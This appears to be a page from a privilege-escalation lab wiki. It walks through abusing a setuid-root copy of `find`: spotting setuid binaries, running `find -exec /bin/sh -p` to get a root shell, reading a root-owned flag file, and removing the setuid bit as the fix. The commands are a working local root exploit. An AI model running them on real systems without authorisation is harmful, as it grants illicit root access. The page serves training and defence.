# C01 · Station A — setuid find · ★☆☆☆

> [[Chapter-01-Overview]] · Next: [[C01-Station-B-GTFOBins-python]]
> Host: `target-suid` · binary: `/usr/local/bin/suid-find`

`find` can start another program. This copy is setuid root, so that program is root.

## Spot it

```bash
find / -perm -u=s -type f 2>/dev/null
ls -l /usr/local/bin/suid-find
```

`-rwsr-xr-x` and owner `root`. It is a normal `find`, with the setuid bit added.

## Do it

```bash
/usr/local/bin/suid-find . -maxdepth 0 -exec /bin/sh -p \;
id
cat /root/flag.txt
```

`-p` keeps the root uid. Without it the shell drops back to labuser1.

## Why

The setuid bit makes `find` run as root. `-exec` tells `find` to run the next program. That program inherits root.

## Fix

Remove the setuid bit: `chmod 755 /usr/local/bin/suid-find`. Do not leave `find` setuid. `find -exec` is a shell.
